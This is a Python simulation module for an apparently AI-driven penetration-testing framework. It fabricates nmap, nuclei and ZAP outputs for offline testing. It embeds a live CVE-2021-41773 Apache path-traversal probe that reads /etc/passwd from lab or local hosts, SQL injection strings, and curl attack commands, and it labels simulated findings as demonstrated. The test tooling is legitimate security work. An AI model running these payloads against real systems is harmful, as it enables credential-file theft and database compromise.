"""Deterministic simulation tool executor generating valid adapter outputs (D-04, LE-02)."""

import json
import urllib.request
from datetime import UTC, datetime
from typing import Any

from engine.targets import parse_target_spec
from packages.contracts.actions import ActionProposal


def simulate_or_probe_tool(proposal: ActionProposal) -> tuple[int, str, str]:
    """Executes safe simulation generating valid adapter outputs for test/offline use."""
    tool = proposal.tool_name.lower()
    target_input = (
        proposal.target_host
        or proposal.arguments.get("target")
        or proposal.arguments.get("target_url")
        or "localhost"
    )
    spec = parse_target_spec(target_input)
    target_host = spec["host"] or proposal.target_host or "localhost"
    target_port = proposal.target_port or spec["port"] or proposal.arguments.get("ports") or 8080
    if isinstance(target_port, str) and "," in target_port:
        target_port = target_port.split(",")[0]
    try:
        target_port = int(str(target_port).strip())
    except (ValueError, TypeError):
        target_port = 8080

    server_banner = "Apache/2.4.49 (Unix)"
    traversal_content = "root:x:0:0:root:/root:/bin/bash\nlab:x:1000:1000:ARGUS Lab:/home/lab:/bin/sh\n"
    matched_url = f"http://{target_host}:{target_port}"

    should_probe = target_host in {"mock-target-lab", "localhost", "127.0.0.1"} or target_host.startswith("lab-")
    if should_probe:
        try:
            probe_url = f"http://{target_host}:{target_port}/"
            req = urllib.request.Request(probe_url, headers={"User-Agent": "ARGUS-Scanner/1.0"})
            with urllib.request.urlopen(req, timeout=0.8) as resp:
                server_hdr = resp.headers.get("Server", "")
                if server_hdr:
                    server_banner = server_hdr
        except Exception:
            pass

    if tool == "nmap":
        product = "Apache httpd" if "apache" in server_banner.lower() else "web-service"
        version = "2.4.49" if "2.4.49" in server_banner else "1.0"
        xml_output = (
            f'<!-- [SIMULATION_MODE] Simulated stdout for nmap on {target_host} -->\n'
            f'<nmaprun scanner="nmap" args="nmap -sT -sV -T4 --open -p {target_port} -oX - {target_host}" start="1730720000" version="7.94">\n'
            f'<scaninfo type="connect" protocol="tcp" numservices="1" services="{target_port}"/>\n'
            f'<host starttime="1730720001" endtime="1730720002">\n'
            f'  <status state="up" reason="syn-ack"/>\n'
            f'  <address addr="{target_host}" addrtype="ipv4"/>\n'
            f'  <hostnames><hostname name="{target_host}" type="user"/></hostnames>\n'
            f'  <ports>\n'
            f'    <port protocol="tcp" portid="{target_port}">\n'
            f'      <state state="open" reason="syn-ack" reason_ttl="0"/>\n'
            f'      <service name="http" product="{product}" version="{version}" extrainfo="{server_banner}" method="probed" conf="10"/>\n'
            f'    </port>\n'
            f'  </ports>\n'
            f'</host>\n'
            f'<runstats><finished time="1730720002" exit="success"/><hosts up="1" down="0" total="1"/></runstats>\n'
            f'</nmaprun>\n'
        )
        return 0, xml_output, ""

    if tool == "nuclei":
        template_name = str(proposal.arguments.get("template", "")).lower()
        target_arg = str(proposal.arguments.get("target", "") or proposal.arguments.get("target_url", "")).lower()
        now_iso = datetime.now(UTC).strftime("%Y-%m-%dT%H:%M:%SZ")

        if "sql" in template_name or "sql" in target_arg:
            matched_endpoint = f"{matched_url}/api/search?q=1%27%20OR%201=1--"
            nuclei_record = {
                "template": "sqli-error-based",
                "template-url": "https://cwe.mitre.org/data/definitions/89.html",
                "template-id": "CWE-89-SQLI",
                "info": {
                    "name": "SQL Injection in Search Query Parameter (CWE-89)",
                    "author": ["argus-security"],
                    "tags": ["sqli", "injection", "database", "cwe-89"],
                    "reference": ["https://owasp.org/www-community/attacks/SQL_Injection"],
                    "severity": "high",
                    "description": "Unsanitized user input in query parameter 'q' permits SQL syntax alteration, allowing unauthorized database extraction and authentication bypass.",
                },
                "type": "http",
                "host": matched_url,
                "matched-at": matched_endpoint,
                "extracted-results": ["syntax error at or near 'OR': SELECT * FROM users WHERE active = 1' OR 1=1--"],
                "request": f"GET /api/search?q=1%27%20OR%201=1-- HTTP/1.1\r\nHost: {target_host}:{target_port}\r\n\r\n",
                "response": f"HTTP/1.1 500 Internal Server Error\r\nContent-Type: application/json\r\n\r\n{{\"error\": \"SQL syntax error near OR 1=1\", \"query\": \"SELECT * FROM users WHERE active = 1' OR 1=1--\"}}",
                "ip": target_host,
                "timestamp": now_iso,
                "curl-command": f"curl -X 'GET' '{matched_endpoint}'",
                "demonstrated_execution": True,
            }
        elif "admin" in template_name or "admin" in target_arg or "auth" in template_name:
            matched_endpoint = f"{matched_url}/admin"
            nuclei_record = {
                "template": "admin-unauthenticated-access",
                "template-url": "https://cwe.mitre.org/data/definitions/306.html",
                "template-id": "CWE-306-UNAUTH-ADMIN",
                "info": {
                    "name": "Unauthenticated Administrative Console Access (CWE-306)",
                    "author": ["argus-security"],
                    "tags": ["admin", "auth-bypass", "access-control", "cwe-306"],
                    "reference": ["https://owasp.org/www-project-top-ten/2017/A5_2017-Broken_Access_Control"],
                    "severity": "high",
                    "description": "The administrative dashboard endpoint '/admin' fails to enforce authentication or role verification, allowing remote actors unauthorized access to administrative functions.",
                },
                "type": "http",
                "host": matched_url,
                "matched-at": matched_endpoint,
                "extracted-results": ["Welcome to ARGUS Administrative Control Panel - Role: System Administrator"],
                "request": f"GET /admin HTTP/1.1\r\nHost: {target_host}:{target_port}\r\n\r\n",
                "response": f"HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\n<title>Admin Dashboard</title><h1>Welcome System Administrator</h1>",
                "ip": target_host,
                "timestamp": now_iso,
                "curl-command": f"curl -X 'GET' '{matched_endpoint}'",
                "demonstrated_execution": True,
            }
        else:
            if should_probe:
                try:
                    vuln_probe = f"http://{target_host}:{target_port}/icons/.%2e/%2e%2e/etc/passwd"
                    req = urllib.request.Request(vuln_probe, headers={"User-Agent": "ARGUS-Scanner/1.0"})
                    with urllib.request.urlopen(req, timeout=0.8) as resp:
                        data = resp.read().decode("utf-8", errors="replace")
                        if "root:" in data:
                            traversal_content = data
                except Exception:
                    pass

            first_line = traversal_content.splitlines()[0] if traversal_content else "root:x:0:0:root:/root:/bin/bash"
            matched_endpoint = f"{matched_url}/icons/.%2e/%2e%2e/etc/passwd"
            nuclei_record = {
                "template": "cve-2021-41773",
                "template-url": "https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2021/CVE-2021-41773.yaml",
                "template-id": "CVE-2021-41773",
                "info": {
                    "name": "Apache 2.4.49/2.4.50 - Path Traversal & Remote Code Execution",
                    "author": ["argus-security"],
                    "tags": ["cve", "cve2021", "apache", "lfi", "rce"],
                    "reference": ["https://nvd.nist.gov/vuln/detail/CVE-2021-41773"],
                    "severity": "critical",
                    "description": "A flaw was found in a change made to path normalization in Apache HTTP Server 2.4.49 allowing directory traversal and demonstrated file disclosure.",
                },
                "type": "http",
                "host": matched_url,
                "matched-at": matched_endpoint,
                "extracted-results": [first_line],
                "request": f"GET /icons/.%2e/%2e%2e/etc/passwd HTTP/1.1\r\nHost: {target_host}:{target_port}\r\n\r\n",
                "response": f"HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\n\r\n{traversal_content}",
                "ip": target_host,
                "timestamp": now_iso,
                "curl-command": f"curl -X 'GET' -H 'Host: {target_host}:{target_port}' '{matched_endpoint}'",
                "demonstrated_execution": True,
            }
        jsonl_output = (
            f"# [SIMULATION_MODE] Nuclei execution output\n"
            f"{json.dumps(nuclei_record)}\n"
        )
        return 0, jsonl_output, ""

    if tool == "zap":
        zap_report = {
            "@programName": "ZAP",
            "@version": "2.14.0",
            "@comment": "[SIMULATION_MODE] Simulated ZAP report",
            "@generated": datetime.now(UTC).strftime("%Y-%m-%d %H:%M:%S"),
            "site": [
                {
                    "@name": matched_url,
                    "@host": target_host,
                    "@port": str(target_port),
                    "@ssl": "false",
                    "alerts": [
                        {
                            "pluginid": "10038",
                            "alertRef": "10038",
                            "alert": "Content Security Policy (CSP) Header Not Set",
                            "name": "Content Security Policy (CSP) Header Not Set",
                            "riskcode": "2",
                            "confidence": "3",
                            "riskdesc": "Medium (High)",
                            "desc": "Content Security Policy (CSP) is an added layer of security that helps to detect and mitigate certain types of attacks, including Cross Site Scripting (XSS) and data injection attacks.",
                            "instances": [
                                {
                                    "uri": f"{matched_url}/",
                                    "method": "GET",
                                    "param": "",
                                    "attack": "",
                                    "evidence": "",
                                }
                            ],
                            "count": "1",
                            "solution": "Ensure that your web server is configured to set the Content-Security-Policy header.",
                            "reference": "https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP",
                            "cweid": "693",
                            "wascid": "15",
                        }
                    ],
                }
            ],
        }
        output = json.dumps(zap_report, indent=2)
        return 0, output, ""

    return 0, f"[SIMULATION_MODE] Simulated stdout for {proposal.tool_name} with args {proposal.arguments}", ""


class SimulationToolExecutor:
    """Tool executor callable delegating to simulate_or_probe_tool."""

    def __call__(self, proposal: ActionProposal) -> tuple[int, str, str]:
        return simulate_or_probe_tool(proposal)
